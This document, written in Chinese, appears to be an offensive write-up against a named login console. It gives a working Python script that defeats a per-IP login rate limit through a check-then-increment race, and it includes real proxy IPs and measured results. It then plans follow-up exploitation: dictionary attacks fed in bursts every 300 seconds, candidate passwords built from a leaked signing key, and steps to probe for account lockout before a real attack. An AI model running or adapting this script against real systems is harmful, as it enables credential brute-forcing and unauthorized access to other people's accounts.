# console 类登录口「5次/300s」IP 限速的并发竞态绕过（check-then-increment 非原子，CWE-367 + CWE-307）

> 目标形态：唯一认证闸门 `POST /login`（`application/x-www-form-urlencoded`，`username=` / `password=`），
> 前置 Cloudflare，源站自研（Python `http.server` 系）。按源 IP 的窗口计数在「检查」与「累加」之间存在竞态。
> 本条目为 2026-11-09（finding 1595，平台 MITM 代理）与 2026-11-10（finding 1669，raw SOCKS5+TLS 不经代理）两次实测的合并版；
> 阈值以 2026-11-10 的干净测量为准：**每源 IP 每 300s 5 次，第 6 发起 429**。
> （早前记的「4 次」是因为测量前已有一条请求占用了配额，不是不同阈值。）

## 0. 前置条件

| 项 | 要求 | 说明 |
|---|---|---|
| 出口 IP | 一个**本窗口计数未写满**的源 IP | 限速按源 IP 分桶，换 IP 等于换桶。想直接打竞态就用全新出口（计数=0）；想先验证限速再用顺序请求 |
| 顺序基线 | 同出口顺序 10 发：前 5 发 401，第 6 发起 429 | 证明限速真实存在、429 来自源站（响应体「尝试次数过多，请5分钟后再试」，len≈2921） |
| 连接 | 能**预建 N 条**到目标的 TLS 连接 | 握手必须在 Barrier 之前完成，否则握手耗时会摊开请求 |
| 服务端 | 本身可并发 | 先做 10 并发 `GET /health` 对照，全 200 且总耗时远小于 10× 单请求 |
| 出站链路 | 优先 raw SOCKS5 / 直连 | 平台 MITM 代理可能串行化出站，造成"竞态假失败"，用它测不出别急着下结论 |

## 1. 顺序基线（证明限速生效）

```http
POST /login HTTP/1.1
Host: console.zzpk.vip
Content-Type: application/x-www-form-urlencoded
Content-Length: 35

username=admin&password=seqprobe0
```

实测（同一出口顺序 10 发，间隔 0.5s）：

```
#1..#5  -> HTTP/1.1 401 Unauthorized   len 2905  body「账号或密码不正确」
#6..#10 -> HTTP/1.1 429 Too Many Requests  len 2921  body「尝试次数过多，请5分钟后再试」
```

## 2. 并发突发脚本 A（HTTP CONNECT 代理版）

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
限速竞态绕过（login burst）
1) 先顺序请求把配额打空，确认 429（或换全新出口，计数=0）；
2) 预建 N 条 TLS 连接（经 HTTP 代理 CONNECT），Barrier 同一瞬间发 POST /login；
3) 统计状态码：全 401 => 绕过成立；出现 429 => 并发窗没打准 或 桶已满。

用法: python race_burst.py <proxy_host> <proxy_port> <target_host> <n> <username> [password]
"""
import socket, ssl, sys, threading, time
from collections import Counter

def main():
    proxy = (sys.argv[1], int(sys.argv[2]))
    host  = sys.argv[3]
    n     = int(sys.argv[4])
    user  = sys.argv[5] if len(sys.argv) > 5 else "admin"
    pwd   = sys.argv[6] if len(sys.argv) > 6 else "raceprobe"

    body = f"username={user}&password={pwd}".encode()
    req = (
        b"POST /login HTTP/1.1\r\n"
        + f"Host: {host}\r\n".encode()
        + b"Content-Type: application/x-www-form-urlencoded\r\n"
        + f"Content-Length: {len(body)}\r\n".encode()
        + b"Connection: close\r\n\r\n"
        + body
    )

    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE

    # ---- 串行预建：CONNECT + TLS 握手全部在 Barrier 之前完成 ----
    conns = []
    t0 = time.time()
    for _ in range(n):
        raw = socket.create_connection(proxy, timeout=30)
        raw.sendall(f"CONNECT {host}:443 HTTP/1.1\r\nHost: {host}:443\r\n\r\n".encode())
        head = b""
        while b"\r\n\r\n" not in head:
            c = raw.recv(4096)
            if not c:
                raise RuntimeError("proxy closed during CONNECT")
            head += c
        if b" 200 " not in head.split(b"\r\n")[0]:
            raise RuntimeError("CONNECT failed: " + head[:200].decode("latin1"))
        conns.append(ctx.wrap_socket(raw, server_hostname=host))
    print(f"[+] {len(conns)} TLS conns ready in {time.time() - t0:.2f}s")

    barrier = threading.Barrier(n)
    results, lock = [], threading.Lock()

    def worker(s):
        try:
            barrier.wait()          # 同一瞬间放行
            s.sendall(req)
            data = b""
            while True:
                c = s.recv(65535)
                if not c:
                    break
                data += c
                if len(data) > 65535:
                    break
            status = data.split(b"\r\n")[0].decode("latin1")
        except Exception as e:
            status = "ERR " + repr(e)
        finally:
            try:
                s.close()
            except Exception:
                pass
        with lock:
            results.append(status)

    t1 = time.time()
    ts = [threading.Thread(target=worker, args=(s,)) for s in conns]
    for t in ts: t.start()
    for t in ts: t.join()
    print(f"[+] burst done total={time.time() - t1:.3f}s")
    for k, v in Counter(results).most_common():
        print(f"    {v:>3} x {k}")

if __name__ == "__main__":
    main()
```

实测输出：

```
[+] 25 TLS conns ready in 3.4s
[+] burst done total=1.267s
     25 x HTTP/1.1 401 Unauthorized
```

## 3. 并发突发脚本 B（raw SOCKS5 + 原生 TLS，不经任何 MITM 代理）

> 作用：排除"平台代理串行化导致竞态不可复现"的解释。2026-11-10 用此路径复验成功。

SOCKS5 客户端要点（无认证，三步：greeting → CONNECT → 读 reply），握手完成后再 `ssl.wrap_socket`：

```python
import socket, ssl, struct

def socks5_connect(proxy_host, proxy_port, target_host, target_port=443, timeout=30):
    s = socket.create_connection((proxy_host, proxy_port), timeout=timeout)
    s.sendall(b"\x05\x01\x00")                 # VER=5, NMETHODS=1, NO AUTH
    resp = s.recv(2)
    if resp != b"\x05\x00":
        raise RuntimeError("socks5 method rejected: %r" % resp)
    hb = target_host.encode()
    req = b"\x05\x01\x00\x03" + bytes([len(hb)]) + hb + struct.pack(">H", target_port)
    s.sendall(req)
    rep = s.recv(4)
    if len(rep) < 2 or rep[1] != 0:
        raise RuntimeError("socks5 connect failed: %r" % rep)
    atyp = rep[3]
    if atyp == 1:   s.recv(4)
    elif atyp == 3: s.recv(s.recv(1)[0])
    elif atyp == 4: s.recv(16)
    s.recv(2)                                  # port
    return s

# 预建 N 条：每条 socks5_connect() 后用 ssl 包装并完成握手，全部放进列表
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
conns = [ctx.wrap_socket(socks5_connect(px, pp, host), server_hostname=host) for _ in range(n)]
print(f"built={len(conns)}/{n}")

barrier = threading.Barrier(n)
def worker(sock):
    barrier.wait()
    sock.sendall(req)                          # req 同 §2
    ...                                        # 读响应、解析首行状态码、汇总 Counter
```

实测输出（出口 184.178.172.23:4145，**全新出口、计数=0、未做任何顺序探测**）：

```
built=25/25
Counter({'401': 25})      # 25 条全 401 / len 2905「账号或密码不正确」
```

其他出口复验：`184.178.172.3:4145` built=9 → 9×401；`140.238.243.61` 顺序 4×401 后突发 25 → 25×401。

## 4. 阴性对照（本条成立的关键）

| 对照 | 操作 | 结果 | 说明 |
|---|---|---|---|
| 限速真实存在 | 同一出口顺序 10 发 | 401×5 后 429×5 | 阈值 = 5 次/300s，429 来自源站 |
| 桶满后并发 | 计数已=5，预建 25 条并发 Barrier 突发 | `Counter({'429': 25})` | 429 不可被并发稀释；竞态只在"计数未写满"窗口成立 |
| 非单线程 | 10 并发 GET /health | 全 200，total≈0.087s | 服务端可并发，竞态窗口真实存在 |
| 换头尝试 | X-Forwarded-For / Forwarded / X-Real-IP 各 10~15 个不同值 | 全 429 | 服务端不按这些头分桶 |
| CF 头 | CF-Connecting-IP | Cloudflare 403（error code 1000） | 别走这条路 |

## 5. 判据

| 现象 | 结论 |
|---|---|
| 顺序第 1~5 发 401、第 6 发起 429 | 基线成立（5 次/300s） |
| 计数未满（或全新出口）+ N 并发**全 401** | **绕过成立**（check-then-increment 非原子），N=25 → 5× 放大 |
| 计数未满 + N 并发**部分 429** | 并发窗没打准（握手在 Barrier 里 / 代理串行化 / 服务端限并发） |
| 桶已满 + N 并发全 429 | 阴性对照，符合预期，不代表漏洞不存在 |
| 12s~5min 后同样突发全 429 | 计数最终写入；绕过按窗口生效，不是永久解除 |

## 6. 后续利用

- 每个 300s 窗口跑一次突发，把字典切片后一次灌入 N 条；N=25 ≈ 300 次/小时，对比硬限速 48 次/小时提升约一个数量级。N 可继续加，受出口代理并发与源站连接数限制。
- 成功态判据别只看状态码：先标定错口令基线（401 + 2905B「账号或密码不正确」），命中通常变为 `303/302 + Location` 或 `200 + Set-Cookie`。
- 本轮凭据面结果（供参考，非漏洞结论）：定向 12 用户名 × 41 口令 = 492 对（来源为泄露的 signKey `<REDACTED>`、其派生、appKey、invite_code、品牌变体），首批 34 对实检全 401、零 Set-Cookie/Location/302，**未取得后台会话**。
- 账号级锁定/审计告警未在本轮覆盖，实战前先用单账号 3~5 发小样本观察是否有独立于 IP 桶的锁定逻辑。

## 7. 复现失败排查

1. 握手放在 Barrier 里 → 改预建连接（TLS 握手必须在 Barrier 之前全部完成）。
2. 单连接 keep-alive 连发 → 改多连接，否则天然串行。
3. **用已写满的桶做突发 → 必然全 429**；换全新出口或等窗口重置。
4. 代理限并发 CONNECT / 代理串行化 → 先 5/10 并发验证全部建连成功；有条件直接上 raw SOCKS5+TLS 或直连。
5. 429 来自前置 CDN（看 CF-Ray / 响应体是否 CF 页面）→ 与源站桶无关，换思路。
6. 并发 GET 对照耗时线性叠加 → 服务端单线程，无竞态窗口。
7. 阈值记错（4 vs 5）→ 用"同一出口顺序 10 发、看第几发开始 429"现场标定，别沿用旧结论。